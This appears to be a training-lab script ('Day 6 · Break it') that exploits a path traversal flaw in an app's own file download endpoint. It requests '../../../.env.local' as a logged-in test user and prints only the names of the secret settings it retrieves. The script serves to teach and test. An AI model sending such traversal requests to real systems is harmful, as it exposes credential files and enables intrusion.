// Day 6 · Break it: ../ in the invoice download link reads files outside the invoices folder.
// Usage: npm run attack:day06-path-traversal
import { start } from "./lib";
import { loginAs, request } from "../checks/lib/http";

async function main() {
  start("Day 6 · Path traversal in /api/files/download");
  const a = await loginAs("userA");
  const name = "../../../.env.local";
  const reply = await request(`/api/files/download?name=${encodeURIComponent(name)}`, { session: a });
  console.log(`GET /api/files/download?name=${name} → ${reply.status}\n`);
  // Show the setting names only, never the values.
  const names = reply.text.split("\n").filter((l) => /^[A-Z_]+=/.test(l)).map((l) => l.split("=")[0]);
  console.log(names.length ? `It returned your .env.local with ${names.length} settings: ${names.join(", ")}` : reply.text.slice(0, 200));
  process.exit(0);
}

main();
